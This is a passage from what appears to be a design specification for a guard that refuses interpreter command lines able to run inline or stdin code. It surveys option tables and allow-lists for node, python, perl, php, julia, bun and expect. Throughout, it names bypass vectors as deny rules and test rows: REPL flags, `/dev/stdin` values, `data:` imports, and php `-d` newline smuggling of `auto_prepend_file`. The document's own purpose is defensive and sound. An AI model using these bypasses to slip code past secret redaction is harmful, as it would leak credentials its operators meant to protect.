  - `-m pdb ./x.py` (a debugger reading commands from stdin);
  - `-m runpy code` and `-m cProfile -m code` (run another named module);
  - `-m idlelib -c 'code'`.

  These are bypasses in released versions, kept under the advisory and out of any public issue.
- **Interactive flags read code from stdin after the script**, and none of them is refused today:
  - python's `-i` (`initconfig.c:407`, `:3092-3093`);
  - node's `-i`/`--interactive` ("Opens the REPL even if stdin does not appear to be a terminal", `cli.md:2209-2215`);
  - lua's `-i` (`lua.c:326-327`, `:764-765`);
  - julia's `-i`/`--interactive` (`jloptions.c:464`, `:919`);
  - php's `-a`/`--interactive` (`php_cli.c:115`, `:662-673`);
  - osascript's `-i` and expect's `-i` (their man pages: interactive mode, commands from stdin).
- **Code inside a module option.**
  - perl's `-M`/`-m` value is compiled as `use <value>;`. Anything after the module name that isn't `=args` is code
    (Perl/perl5 f3409f8e6576, `perl.c:2199-2235`, `use_args`; perlrun: "You can use quotes to add extra code after the module name", `perlrun.pod:720`).
    Since 5.39.8 the value may also be the next word (`:728-731`). perl's `-d` runs the debugger, which reads stdin,
    and `-d:Mod…` is compiled into `use Devel::…` with the rest of the word (`perl.c:3830-3856`).
  - node's `--import` accepts a `data:` URL, whose text is the module's code (`esm.md:231`, "data: imports";
    `cli.md:2031`). So does `--experimental-loader`/`--loader` on Node 20 (`v20.18.0` `cli.md:949`).
- **Valued options read as flags**, so the value is taken for the script and the scan stops before `-e`/`-c`/`-r`:
  - python's `--check-hash-based-pycs` (`getopt.c:45`);
  - node's `--experimental-loader` and `--env-file`, and every other valued option `run`'s node table lacks;
  - php's `-S`, `-F`, `-f` and all its long options (php/php-src, `sapi/cli/php_cli.c`; the released line php-8.4.0, OPTIONS table `:125-167`, whose long-only `--rf`/`--rfunction`, `--rc`/`--rclass`,
  `--re`/`--rextension`, `--rz`/`--rzendextension`, `--ri`/`--rextinfo`, `--ini` and `--repeat` (`:152-165`) are in
  no php list, so `ClosedLong` refuses them (an over-refusal; GLM r13 M-3), compared with master
  e2c31dd68796, `:115-155`. The two tables are identical except that master drops `{'z', 1, "zend-extension"}`
  (8.4.0 `:151`, handled at `:790`)). `--run`, `--process-code`,
    `--process-begin` and `--process-end` take code;
  - julia's `-H`, `-m`, `-P`, and `-O`/`-g`, which take the next word (`jloptions.c:456`, `:883-894`), and its
    required-argument long options.

### Design

**Placeholders in Task 4** (round 10, GLM r9 I1), stated once. Every Task 4 check that must match a whole word is
skipped before substitution for a word holding `{`: perl's `-M`/`-m` name, python's `-m` name, `ClosedLong`'s name,
`StdinOptionNames`, and the php `-d` key. `run` checks the substituted argv again, and the broker's rule D refuses
such a template, as in Tasks 2 and 3. Checks that read a literal prefix judge that literal part with or without a
placeholder after it: the code-file allow-list's characters before the placeholder, and `IsInputPath`.

**The broker's script probe** (GLM r6 C1). T68a's `Script()` (`BrokerTemplatePolicy.cs:787-799`) takes as the
script the first word after the interpreter that doesn't start with `-` and whose replacement by `/dev/stdin` makes
the earlier check refuse. Once Task 4 checks valued options' values for stdin, that probe would stop at a value
(`node --env-file /dev/stdin …`). Then `s` would be the value's index, and rule D would let R97, R98, R107 and R109
load.
- **The change:** `Script()` skips word `j` when word `j - 1` is a valued long option without `=`, or a short cluster
  that ends in a `Valued` or `NextWordLetters` letter. A valued option's separate value is never a script candidate.
- R97, R98, R107 and R109 stay in the refused theory at the same `k`, as pins.
- Break it once: drop the skip, and all four must fail (they load).

**Values that name code or a file of code** (GLM r5 C-1 and I-3, fail closed; an **allow-list** since round 12,
controller ruling after GLM r11 I2/I4 and MiMo r11 I1/I2: a blocklist of schemes plus normalisation can always be
out-normalised). An option whose value is a file or module the interpreter runs, preloads or reads code or settings
from is not skipped unchecked. Its value (attached, after `=`, or the next word) is checked in two steps:
1. **The allow-list.** The value must match `^[A-Za-z0-9._/-]+$` (a relative or absolute POSIX path of those
   characters only) or a Windows drive path `^[A-Za-z]:[\\/][A-Za-z0-9._\\/-]*$`.
   - Anything else is refused: `'<program> <option> <value>' names code the check can't read, which can transform
     and print secrets past redaction.` plus `WayOut`, with `Printable` words.
   - That covers quotes, whitespace (leading, inner, tab, CR, LF), `%` (percent-encoding), `:` outside the drive
     form (every URL scheme: `file:`, `file://localhost/…`, `php://`, `data:`, `phar:`, `https:`), `=`, `;`, `~`,
     `$`, `\` outside the drive form, `@`, control characters and non-ASCII.
   - **A value starting with `//` is refused** (round 13, MiMo r12 I-2). On Windows it is a UNC path to another
     machine. A `\\` start is already outside the character set.
   - `file:` is no longer stripped: any `file:` value is refused, and the operator writes the plain path. This
     closes MiMo r11 I1's `file://localhost/dev/stdin` and GLM r11 I4's normalisation cases by construction.
2. **Then the stdin check:** the value is refused with the stdin reason when `IsInputPath` holds (`/dev/stdin`,
   `/dev/fd/0`, `/proc/self/fd/0` and the like pass step 1 and stop here).

Over-refusals, stated in the docs (decided, not an open question; allowing `@` would be a loosening and needs the
owner; GLM r12 M8, MiMo r12 Minor 4):
- a code file whose path holds a space or any character outside the allow-list must be renamed, or loaded from a
  script of the operator's own;
- that includes `@`, so a scoped npm specifier such as `--import @scope/pkg` is refused;
- `node:` built-ins (`--import node:fs`) are refused too, which can't be renamed (MiMo r12 Minor 6).

Residual, pre-existing and in the docs: a symlink or fifo under a plain name (`./m` → `/dev/stdin`) passes both steps.
The check reads names, not the file system (MiMo r12 Minor 6).

**Placeholders and empty literal parts** (GLM r12 M4): when a code-file value holds a placeholder, only its literal
part before the placeholder is judged by step 1. An empty literal part (`--import {{a}}`) is not judged before
substitution, and `run` judges the substituted value.

**A name in `InputValuedLong` that is not in `ValuedLong` never takes the next word** (GLM r12 M2). At node main
the three config-file options are like this. Only their `=value` form carries a value, and that is what is checked.
`--experimental-config-file` is in no list bare (an arity conflict, below).

Two fields carry these options, `InputValued` (short letters) and `InputValuedLong`, extending Task 3's field of that
name. The values this applies to are:
- php's `-f`, `-F` and `-c` and their long spellings;
- php's `-d`/`--define` is not in this list: it has its own allow-list of keys (below, "php `-d`").
- node's and bun's options that name code or settings, as generated below;
- ruby's `-r`;
- julia's `-L`, `--load`, `-J` and `--sysimage`;
- bash's `--rcfile` and `--init-file`;
- R's `-f`/`--file`, and expect's `-f`/`-b` (script options).

The survey of every value-taking option in the tables:
- **node** (regenerated mechanically in round 12; MiMo r11 I2, GLM r11 I5). The method:
  - every `std::string` or `std::vector<std::string>` option in `node_options.cc` at both commits is listed with its
    help text (there are 66 at 8612d93aed94 and 38 at v20.18.0);
  - each is classified by reading direction: does node load a module, a script or a code, config, env or settings
    file from it, or only write to it or take a name or setting?

  The code-or-settings set (21 spellings, 19 distinct options: `-r` is `--require`, and `--loader` is
  `--experimental-loader`; GLM r12 M6):
  - `-r`/`--require`, `--import`, `--experimental-loader`/`--loader` (modules);
  - `--env-file`, `--env-file-if-exists` (an env file can carry `NODE_OPTIONS`);
  - `--config-file`, `--experimental-config-file`, `--experimental-default-config-file` (a config's `nodeOptions`
    can carry `--import`; `node_config_file.cc:516-519`);
  - `--experimental-package-map` (which code a specifier loads);
  - `--experimental-policy`;
  - `--test-reporter`, `--bench-reporter` (an ESM import of the value, `test_runner/utils.js:227-228`);
  - `--test-global-setup` (`utils.js:719-728`);
  - `--snapshot-blob` (restores a startup snapshot);
  - `--build-snapshot-config`, `--experimental-sea-config`, `--build-sea` (JSON naming a main script);
  - `--openssl-config` (can name providers or engines to load);
  - `--vfs-load` (mounts a folder or archive and runs its entry point).

  The rest write files or take names or settings:
  - `--diagnostic-dir`, the `--cpu-prof-*`/`--heap-prof-*` names and folders, `--redirect-warnings`, `--tls-keylog`,
    the `--report-*` options, `--trace-event-file-pattern`, `--test-reporter-destination`,
    `--bench-reporter-destination`;
  - `--localstorage-file` (data), `--test-rerun-failures` (a state file of test names), `--watch-path`,
    `--allow-fs-*`, `--conditions`, `--input-type`, `--run`, and the pattern, signal and title options.

  Test-reporter names such as `spec` pass the allow-list. `--entry-url` is a flag, and the script word it makes a URL
  is refused by the allow-list unless it is a plain path (Y43, Y51).
  - **The config-file options** (GLM r11 M6, GLM r13 I-1, round 14):
    - At main, node rewrites each bare form to `--config-file=node.config.json` before parsing
      (`node_config_file.cc:25-28`, `:45-66`, `:82-86`), so all three take no next word there.
    - On the released lines that have it (v22.20.0 `node_options.cc:694`, `node_options.h:263`; v24.13.0
      `:813-815`, `node_config_file.cc:17-22`), `--experimental-config-file` binds a `std::string` and takes the
      next word.
    - So it is an **arity conflict**: refused bare, and `--experimental-config-file=path` known and checked by the
      allow-list.
    - `--config-file` exists only at main (a flag there), and `--experimental-default-config-file` is a `bool` at
      v22.20.0 and v24.13.0 and a flag at main: both are flags.
    - Their `=path` forms are checked by the allow-list.
- **php:** `-f`/`--file`, `-F`/`--process-file`, and `-c`/`--php-ini` (an ini file can set `auto_prepend_file`).
  `-z` is refused outright (below). **php `-d`** (round 13, controller ruling: an allow-list of keys, replacing the
  round-11/12 key blocklist).
  - **Every spelling:** `-d k=v`, `-dk=v`, `-d=k=v` (php's `=` skip), `--define k=v`, `--define=k=v`, and a bare key
    with no `=` (php sets it to `1`).
  - **The key** is the text before the first `=`, trimmed of whitespace and compared ignoring case. It must be one
    of: `memory_limit`, `max_execution_time`, `error_reporting`, `display_errors`, `display_startup_errors`,
    `log_errors`, `date.timezone`, `default_charset`, `precision`, `serialize_precision`, `html_errors`,
    `implicit_flush`, `output_buffering`.
    - Each was checked in php-8.4.0's `php.ini-development` (`:433`, `:407`, `:485`, `:502`, `:511`, `:521`, `:964`,
      `:716`, `:202`, `:311`, `:555`, `:288`, `:226`): a size, a number, a flag, a time zone or a charset. None runs
      code, names a file, or names a callback.
    - No key was added beyond the controller's list. `output_handler`, `error_log`, `include_path`, `extension`,
      `zend_extension`, `opcache.*` and every other key are refused.
  - **Trimming** is .NET `string.Trim()` on the key (GLM r13 M-2). A placeholder in a `-d` value fails the value rule
    and is refused before substitution, an over-refusal kept fail closed: a template `-d memory_limit={m}` is
    refused, so write the value literally.
  - **The value** (the text after the first `=`, untrimmed) must match `^[A-Za-z0-9._/+-]*$`. So there are no line
    breaks, quotes, `;`, `$`, spaces, `&` or `~`.
    - This closes GLM r12 C1 by construction. php's `php_ini_builder_define` (php-8.4.0 `main/php_ini_builder.c:63-81`,
      master e2c31dd68796 `:61-79`) copies the argument into INI text, and the scanner ends a directive at a line
      break (`zend_ini_scanner.l:358`, `:570`), so `x=1\nauto_prepend_file=…` would be two directives.
    - An `error_reporting` expression such as `E_ALL&~E_NOTICE` is refused (over-refusal); `E_ALL` or `-1` is
      allowed.
  - **Every other `-d`** is refused with: `'php -d <key>' sets a php setting tswap doesn't allow from the command line:
    put it in a php.ini of your own (php -c) or in a script.` plus `WayOut`, through `Printable`.
  - This also settles GLM r12 I1 (`opcache.preload`), MiMo r12 I-1 (`extension`, `zend_extension`, consistent with
    `-z`) and GLM r12 M10.
  - Over-refusal, in the docs: other php settings must go in a php.ini the operator controls, which `-c` names (a
    plain path, step 1).
- **julia:** `-L`/`--load`, and `-J`/`--sysimage`.
- **ruby:** `-r`.
- **bun** (classified the same way from its generated valued list).
  - Code or settings: `-r`/`--preload`, `--require`, `--import`, `--env-file`, `--tsconfig-override`, and
    `--jsx-import-source` (a module specifier bun imports). `-c`/`--config` takes its value only after `=`, and
    that value is checked, since a bunfig can list preloads (GLM r8 M-4).
  - `--jsx-factory` and `--jsx-fragment` put the caller's expression into the transpiled code, so they are refused
    as inline code, as `-d`/`--define` is (MiMo r11 I2; fail closed). They move from the valued list to
    `InlineLong` (inline is checked first), so bun's valued list is 53 (GLM r12 M3).
  - The rest take names or settings (`--loader`'s `.ext:loader` map, `--main-fields`, `--conditions`, `--cwd`,
    `--shell`, …).
- **bash:** `--rcfile` and `--init-file` (Task 3).
- No such option: python (`-W`, `-X` and `--check-hash-based-pycs` take settings), perl (`-M`/`-m` take module names
  and are checked as such; `-I` takes a folder), lua (`-l` names a module, not a path), Rscript (`--file` is refused
  outright), tclsh, wish (`-encoding` takes a name) and jshell (refused outright).

- **python.** `PythonSyntax` becomes:
  - `Inline: "ci"` (`-i` reads stdin);
  - `Valued: "WX"` (`Q` was Python 2's and python 3 rejects it, so dropping it is tighter). **`x` stays a flag**
    (round 9, GLM r8 I-2 checked and not taken). In `SHORT_OPTS` (`getopt.c:35`, `"…W:xX:?"`) the character after
    `x` is `X`, not `:`, and `getopt.c:168` tests `*(ptr + 1) == L':'`. So `-x` takes no value. `initconfig.c:3135-3137`
    sets `skip_source_first_line` and reads no argument. The part that matters, `W:xX:?`, holds at v3.8.0, v3.10.0, v3.12.0 and
    v3.14.0 (`"…W:xX:?"`), so there is no version conflict. Listing `x` as valued would open a hole: in
    `python3 -x -c 'code'` the check would take `-c` as `x`'s value. Rows Y57 (refused) and YL10 (allowed) pin it.
  - `ValuedLong: ["--check-hash-based-pycs"]`, `KnownLong: ["--help", "--version", "--help-env", "--help-xoptions",
    "--help-all"]`, `ClosedLong: true` (CPython matches long options exactly, `getopt.c:133`);
  - and `EndsOptions: "m"` kept, with the module check run in that branch (below).

  The module is the rest of the cluster or the next word. Let `top` be its name up to the first `.`. If `top` is in
  `PythonStdlibModules` and `top` is not in `PythonModuleAllowList`, the word is refused (compared on `top`, so
  `venv.__main__` loads as `venv` does; GLM r10 M1): `'<python> -m
  <module>' runs a standard-library module that can run code from its arguments or stdin, which can transform and
  print secrets past redaction.` plus `WayOut`. Any other module is a third-party module, which is code from files,
  as a script is. It is allowed as today, and the scan stops there as today.
  - `PythonStdlibModules`: CPython's `Python/stdlib_module_names.h` at python/cpython
    f9704bedd09b961dac0d9485df0eaf53b8cdd6ee (main, 2026-12-02) (the source of
    `sys.stdlib_module_names`), plus `test`, `__hello__` and `__phello__`, which the header leaves out. A module
    the standard library adds later is a third-party name to this check: recheck the list when a new CPython is
    released, as with rsync's table in T68a.
  - `PythonModuleAllowList`, standard-library modules that run no code from their arguments or stdin and run no
    other module:
    - `venv`, `ensurepip`, `unittest` (imports test modules by name: code from files);
    - `compileall` and `py_compile` (compile, never run);
    - `site`, `sysconfig`, `platform`, `calendar`, `zipapp`.

    Kept off it on purpose: printers, encoders and copiers, which `run` refuses as programs (`base64`, `quopri`,
    `gzip`, `zipfile`, `tarfile`, `json.tool`, `http.server`, `pickle`), and anything that is a REPL, a debugger, a
    profiler or a module runner.
  - **Why a stdlib allow-list, not a full allow-list.** Refusing every module but a short list would refuse
    `python -m mytool`, the module form of a script file, which `run` allows by design (issue #105: code from files)
    and which `InlineCodeBlockTests.cs:221` pins. The standard library is the one fixed set python ships, and
    `stdlib_module_names` lists it exactly.
  - A module name holding a placeholder (`{`) is not judged before substitution, as in Tasks 2 and 3.
  - `PythonSyntax` keeps `EndsOptions: "m"`. `CheckInterpreter`'s `EndsOptions` branch runs the module check before
    it returns, so T68a's readers, which stop at `-m`, see the same syntax (I3 and I14 stay refused).
  - `-X presite=<value>` (3.13+ debug builds; GLM r11 M11, MiMo r12 I-3). CPython f9704bed `pylifecycle.c:1292-1350`
    (`run_presite`, called at `:1471` during start-up, before the script runs):
    - it imports the module named by the value;
    - with `module:func` it also calls that function with no arguments;
    - then start-up goes on, and the script, `-c` or `-m` runs as usual.

    The check models exactly that:
    - `X` is in `Valued`, so the scan **continues** after `-X`'s value. A later `-c` is still read, unlike `-m`,
      whose `EndsOptions` stops the scan.
    - A `presite=` value holding `:` is refused as inline code (`code:interact` is a REPL on stdin).
    - Otherwise the module check runs on it as on `-m`'s name. The attached and separate forms both count
      (`-Xpresite=code`, `-X presite=code`).

    Rows Y66 and Y78.
  - Third-party REPLs (`python -m IPython`, `duckdb`, `pgcli`) stay allowed under the "third-party module is a file"
    rule. That is an accepted consequence of issue #105's model (GLM r5 M-6). `pip` is not in the header, so
    `python -m pip` loads.
- **node, nodejs.** `Inline: "epi"` (`-i` reads stdin), `InlineLong: ["--eval", "--print", "--interactive"]`, and
  `ClosedLong: true` with `KnownLong` and `ValuedLong` taken from **node's own option parser**, not from the doc
  headings (GLM r5 I-1: the headings' shape misreads about 25 valued options as flags).
  - Every `AddOption` in `src/node_options.cc` at nodejs/node 8612d93aed94, and at v20.18.0, is classified by the
    type of the member it binds in `src/node_options.h`. A `bool` is a flag. A `std::string`,
    `std::vector<std::string>`, integer or `HostPort` takes a value, separate or after `=`.
  - `AddAlias` entries take their target's arity.
  - The V8 options node lists (`V8Option{}`) are classified the same way, as their `--help` gives them.
  - The two lists go in the code with a comment naming both commits and the method. An option in neither list is
    refused by `ClosedLong`. Recheck them when a new Node major is released.
  - A `data:` value of `-r`/`--require`, `--import`, `--experimental-loader` or `--loader` is refused by the
    code-file allow-list (round 12; `:` is outside it).
  - `--entry-url` is a flag (`entry_is_url`, a `bool`). It makes the script word a URL, so with it the script word
    goes through the code-file allow-list (a `data:` or `file:` URL is refused; `cli.md:1339`; GLM r5 I-2) and then
    the stdin check.
  - `--inspect`, `--inspect-brk`, `--inspect-wait`, `--inspect-brk-node`, `--debug`, `--debug-brk`, `--force-fips`
    and `--stack-trace-limit` take a value only after `=`. Node registers the `=` forms as separate options
    (`--inspect=` and so on); a separate word is never consumed. They are flags here.
  - Node accepts `--no-<name>` for a boolean option: such a word is known when `--<name>` is a flag.
  - V8 flags node doesn't register are refused by `ClosedLong`: an over-refusal.
  - **The generated lists** (round 8, regenerated mechanically; GLM r7 I-1, MiMo r7 I-1 and I-2).
    - **Method:**
      - Every `AddOption` and `AddAlias` call in `src/node_options.cc` is read with balanced parentheses, at both
        commits.
      - An `AddOption`'s arity is the type of the member it binds, looked up in `src/node_options.h`. `bool` (and
        `BOOL_FIELD`, `NoOp`) is a flag. A `V8Option{}` is a flag, since node hands the word to V8 and takes no next
        word. Any other type takes a value, separate or after `=` (`node_options-inl.h:469-507`).
      - An `AddAlias` takes the arity of the last token it expands to. If that token is a literal value rather than
        an option, the alias is a flag (`--trace-events-enabled` expands to `--trace-event-categories
        v8,node,node.async_hooks`).
      - Names ending in `=` are node's attached-value registrations (`--inspect=` and so on): a word
        `--name=value` is known, and `--name` alone is a flag.
    - **The pinned versions** (widened in round 14, GLM r13 I-1): 8612d93aed94 (main), v20.18.0, v22.20.0 and
      v24.13.0, the released lines a host is likely to run.
      - The lists are the union of the options at any pin. An option at some pins takes their arity.
      - **The rule:** an option whose arity differs across any of the pins is an arity conflict. It is refused bare
        (`ClosedLong`: it is in neither list), and its `--name=value` form is known, with the value checked by the
        allow-list where the option names code.
      - main's bare-form rewrite of the three config-file options overrides their member type at main (above).
      - `--experimental-quic`'s member is inside `#ifdef NODE_OPENSSL_HAS_QUIC` at v24.13.0 (`node_options.cc:560-563`,
        `.h:131`, a `bool`): a flag.

      Two options conflict, `--stack-trace-limit` and `--experimental-config-file`. One of them:
      `--stack-trace-limit` (valued at 8612d93aed94, `node_options.cc:1594-1597`; a V8 flag at v20.18.0). A separate
      value could be the script under v20, so bare `--stack-trace-limit` is refused. Its `--stack-trace-limit=N`
      form is known, since an attached value never moves the script. Round 7's "no arity conflict" claim was false.
      Mechanism (GLM r8 M-3, MiMo r8 Minor 3): `--stack-trace-limit=` joins the attached-value forms below.
      `--stack-trace-limit` itself is in neither list, so `ClosedLong` refuses it bare (Y52), and YL10 allows
      `--stack-trace-limit=100`. `--experimental-config-file` is handled the same way (Y80, YL13).
    - **Valued (93):**
        `--allow-env --allow-fs-read --allow-fs-write --bench-gc --bench-isolation --bench-name-pattern
        --bench-reporter --bench-reporter-destination --bench-samples --bench-warmup --build-sea
        --build-snapshot-config --conditions --cpu-prof-dir --cpu-prof-interval --cpu-prof-name --debug-port
        --diagnostic-dir --disable-proto --disable-warning --dns-result-order --env-file --env-file-if-exists
        --eval --experimental-default-type --experimental-loader --experimental-package-map
        --experimental-policy --experimental-sea-config --experimental-test-isolation
        --experimental-test-tag-filter --heap-prof-dir --heap-prof-interval --heap-prof-name
        --heapsnapshot-near-heap-limit --heapsnapshot-signal --icu-data-dir --import --input-type --inspect-port
        --inspect-publish-uid --loader --localstorage-file --max-http-header-size
        --max-old-space-size-percentage --network-family-autoselection-attempt-timeout --openssl-config
        --policy-integrity --process-timeout --redirect-warnings --report-dir --report-directory
        --report-filename --report-signal --require --run --secure-heap --secure-heap-min --security-revert
        --security-reverts --snapshot-blob --test-concurrency --test-coverage-branches --test-coverage-exclude
        --test-coverage-functions --test-coverage-include --test-coverage-lines --test-global-setup
        --test-isolation --test-name-pattern --test-random-seed --test-reporter --test-reporter-destination
        --test-rerun-failures --test-shard --test-skip-pattern --test-timeout --title --tls-cipher-list
        --tls-keylog --trace-event-categories --trace-event-file-pattern --trace-require-module
        --unhandled-rejections --use-largepages --v8-pool-size --vfs-load --watch-kill-signal --watch-path -C -e
        -pe -r`
    - **Flags (180; round 14 adds `--async-context-frame`, `--experimental-async-context-frame` and
      `--experimental-transform-types` from v22.20.0/v24.13.0 and drops `--experimental-config-file`):**
        `--abort-on-uncaught-exception --addons --allow-addons --allow-child-process --allow-ffi --allow-fs-vfs
        --allow-inspector --allow-net --allow-openssl-store --allow-wasi --allow-worker --async-context-frame
        --bench --build-snapshot --check --completion-bash --config-file --cpu-prof --debug
        --debug-arraybuffer-allocations --debug-brk --deprecation --disable-sigusr1 --disable-wasm-trap-handler
        --disallow-code-generation-from-strings --enable-etw-stack-walking --enable-fips
        --enable-fips-indicator-events --enable-network-family-autoselection --enable-source-maps --entry-url
        --es-module-specifier-resolution --experimental-abortcontroller --experimental-addon-modules
        --experimental-async-context-frame --experimental-bench --experimental-default-config-file
        --experimental-detect-module --experimental-dtls --experimental-eventsource --experimental-fetch
        --experimental-ffi --experimental-global-customevent --experimental-global-navigator
        --experimental-global-webcrypto --experimental-import-meta-resolve --experimental-import-text
        --experimental-inspector-network-resource --experimental-json-modules --experimental-modules
        --experimental-network-imports --experimental-network-inspection --experimental-permission
        --experimental-print-required-tla --experimental-quic --experimental-repl-await --experimental-report
        --experimental-require-module --experimental-shadow-realm --experimental-specifier-resolution
        --experimental-sqlite --experimental-storage-inspection --experimental-stream-iter
        --experimental-strip-private-modules --experimental-strip-types --experimental-test-coverage
        --experimental-test-module-mocks --experimental-test-snapshots --experimental-top-level-await
        --experimental-transform-types --experimental-vfs --experimental-vm-modules
        --experimental-wasi-unstable-preview1 --experimental-wasm-modules --experimental-web-worker
        --experimental-websocket --experimental-webstorage --experimental-worker
        --experimental-worker-inspection --expose-gc --expose-internals --extra-info-on-fatal-exception
        --force-async-hooks-checks --force-context-aware --force-fips
        --force-node-api-uncaught-exceptions-policy --frozen-intrinsics --global-search-paths
        --harmony-shadow-realm --heap-prof --help --hide-internal-stack-frames --http-parser
        --huge-max-old-generation-size --insecure-http-parser --inspect --inspect-brk --inspect-brk-node
        --inspect-wait --interactive --interpreted-frames-native-stack --jitless --max-heap-size
        --max-old-space-size --max-semi-space-size --napi-modules --network-family-autoselection
        --node-memory-debug --node-snapshot --openssl-legacy-provider --openssl-shared-config
        --pending-deprecation --perf-basic-prof --perf-basic-prof-only-functions --perf-prof
        --perf-prof-unwinding-info --permission --permission-audit --preserve-symlinks --preserve-symlinks-main
        --print --process-timeout-worker-stacks --prof --prof-process --report-compact --report-exclude-env
        --report-exclude-network --report-on-fatalerror --report-on-process-timeout --report-on-signal
        --report-uncaught-exception --require-module --strip-types --test --test-coverage-include-all
        --test-forbid-only --test-force-exit --test-only --test-randomize --test-udp-no-try-send
        --test-update-snapshots --throw-deprecation --tls-max-v1.2 --tls-max-v1.3 --tls-min-v1.0 --tls-min-v1.1
        --tls-min-v1.2 --tls-min-v1.3 --trace-atomics-wait --trace-deprecation --trace-env --trace-env-js-stack
        --trace-env-native-stack --trace-events-enabled --trace-exit --trace-promises --trace-sigint
        --trace-sync-io --trace-tls --trace-uncaught --trace-warnings --track-heap-objects --use-bundled-ca
        --use-env-proxy --use-openssl-ca --use-system-ca --v8-options --verify-base-objects --version --warnings
        --watch --watch-preserve-output --webstorage --worker-snapshot --zero-fill-buffers -c -h -i -p -v`
    - **Attached-value forms (9):** `--debug-brk= --debug= --force-fips= --inspect-brk-node= --inspect-brk= --inspect-wait= --inspect= --stack-trace-limit= --experimental-config-file=`.
      For the first seven, `--name` alone is a flag. For the last two (the arity conflicts), the bare name is refused.
    - Checked: `--experimental-loader` is in the valued list (93 entries since round 12, unchanged with four pins; MiMo r12 Minor 1).
    - Some real node options are left out (V8 flags node doesn't register): `ClosedLong` refuses them, which is an
      over-refusal (MiMo r7 M-5).
  - **The loop test** (rewritten so it can pass; GLM r7 I-4). One theory row per valued option, generated by
    `MemberData` from the same table the code uses (`Validation`'s node table, read through a test-only accessor):
    - `["node", "<opt>", "x", "-e", "code"]` is refused: the option consumes `x`, so `-e` is read.
    - For each `InputValuedLong` option, `["node", "<opt>", "/dev/stdin", "./x.js", "{{x}}"]` is refused.

    bun gets the same pair. Row Y52 `["node", "--stack-trace-limit", "100", "-e", "console.log('{{x}}')"]` is refused,
    and so is Y53 `["node", "--trace-events-enabled", "-e", "console.log('{{x}}')"]` (the flag doesn't swallow `-e`).
- **perl.** `Inline: "eEd"` (`-d` in every form). A `-M`/`-m` value, attached or the next word, must match
  `^-?[A-Za-z_][A-Za-z0-9_]*(::[A-Za-z0-9_]+)*(=.*)?\z`. That is a module name, then nothing or `=args`, which perl
  quotes with NUL delimiters (`perl.c:2228-2231`). Anything else is refused as inline code. A value holding `{` is
  not judged before substitution (GLM r9 I1; I9 depends on it). The documented form
  `-M'Module qw(args)'` (`perl.c:2202`) is refused: an accepted over-refusal (write `-MModule=args`; GLM r5 M-3).
- **php.**
  - `Inline: "rBREaz"`, `Valued: "cdtSFf"`, and `InputValued: "fFc"`. See "Values that name code or a file of
    code"; GLM r5 C-1: with `f` valued and unchecked, `php -f /dev/stdin {{x}}` would be allowed, while today it is
    refused.
  - **A short option's value after `=`** (round 12, GLM r11 I3). php's getopt skips one `=` after a short option
    that takes a value (`main/getopt.c:168-171` at php-8.4.0). So for php's valued letters the value of `-f=/x` is
    `/x`, and of `-d=k=v` is `k=v`; the allow-list and stdin check then apply. Rows Y65.
  - **`-z`/`--zend-extension`** (round 10, MiMo r9 I-1) is refused outright, with the inline-code reason, in every
    spelling (`-z f`, `-zf`, in a cluster, `--zend-extension[=f]`). At 8.4.0 it loads a Zend extension, which is
    native code. At master it is an unknown option, and php prints its usage and exits
    (`php_getopt` returns `'?'`, `php_cli.c:1288-1289`; GLM r11 M9). Modelling it as valued would hide the next word
    from the check for no gain. Refusing the word is right for both, and no documented `run` use needs it.
    Row Y59.
  - `InlineLong: ["--run", "--process-code", "--process-begin", "--process-end", "--interactive", "--zend-extension"]`;
  - `ValuedLong: ["--php-ini", "--define", "--process-file", "--file", "--server", "--docroot"]`, with
    `InputValuedLong: ["--file", "--process-file", "--php-ini"]`, and the `-d`/`--define` key check;
  - `KnownLong`: php's no-argument names (`--no-chdir`, `--profile-info`, `--help`, `--info`, `--syntax-check`,
    `--modules`, `--no-php-ini`, `--no-header`, `--hide-args`, `--syntax-highlight`, `--syntax-highlighting`,
    `--strip`, `--usage`, `--version`);
  - `ClosedLong: true`.
- **lua.** `Inline: "ei"`.
- **julia.**
  - `Inline: "eEi"`, `Valued: "HJLtpCmP"`, and `InputValued: "LJ"`. Per JuliaLang/julia d920365b4fea
    `src/jloptions.c` (GLM r6):
    - `:456` gives the letters;
    - `:470` maps `--print` to `-E` (inline, `:621-622`);
    - `:482` maps `--project` to `-P`, an optional long option whose short form requires its value (`P:`,
      `:783-785`), so `P` is valued;
    - `-m` is `--module`, a package's entry point, which is code from files.
  - `ConditionalValued: {O: 0 1 2 3; g: 0 1 2}` (`g`'s case, `jloptions.c:600-611`; MiMo r7 M-4, r8 Minor 4). `--bug-report` is refused as
    inline code: it shares the `cmds` block with `-e`/`-m` (`jloptions.c:472`) and can end in an interactive prompt
    on stdin.
  - `O` and `g`: getopt (`O:`, `g:`) consumes the next word unconditionally, and julia then rejects any value
    outside its case and exits, running nothing (`O`: `0`-`3`, `:883-894`; `g`: the values of its case,
    `:600-612`). The check consumes the next word only when it is one of those values.
    - For an accepted value, that is what julia does.
    - For any other word julia runs nothing, so reading that word as a further option only over-refuses.
    - This is how `InlineCodeBlockTests.cs:94` (`julia -O -e …`) stays refused: `-e` is not an `O` value, so it is
      read as `-e` and refused as inline code, while real julia exits on "invalid argument to -O".
    - Y27 (`-O 3 -e …`) is refused at `-e`.
  - `InlineLong: ["--eval", "--print", "--interactive"]`;
  - `ValuedLong`: the `required_argument` long options of `jloptions.c:457-531` other than `--eval` and `--print`,
    with `InputValuedLong: ["--load", "--sysimage"]`;
  - `KnownLong`: its `no_argument` and `optional_argument` ones (an optional argument is never the next word);
  - `ClosedLong: true` (getopt_long: abbreviations are refused, fail closed).
- **expect `-b`** (round 11, MiMo r10 I2). Confirmed in expect 5.45.4's release tarball (sourceforge
  `expect5.45.4.tar.gz`, sha256 `49a7da83b0bdd9f46d04a04deec19c7767bb9a323e40c4781f89caf760b92c34`):
  - `exp_main_sub.c:703` reads options with `getopt(argc, argv, "+b:c:dD:f:inN-v")`.
  - `-b` takes the command file exactly as `-f` does (`:745-751`).
  - Parsing goes on after both, and `-c`'s commands are evaluated during the loop (`:711-718`).

  So `ScriptOption: "fb"`: the value is the script, checked as a script, and the later-inline search refuses a
  `-c` after it. Row Y61. `-D` takes an integer (`:723-743`) and stays refused with `Inline` `D`.
- **osascript, expect.** `i` joins `Inline` (osascript(1): "Interactive mode: osascript will prompt for one line at a
  time"; expect(1): "-i … interactively prompt for commands"). expect's `-D` joins it too. expect(1): "The -D flag
  enables an interactive debugger. An integer value should follow." The debugger reads stdin, as perl's `-d` does
  (GLM r6 I3).

**ruby, bun, Rscript, tclsh, wish and jshell** (round 6; the round-5 residual, now inside the class). Each is
checked against its own source. Five fail-opens today are closed here.

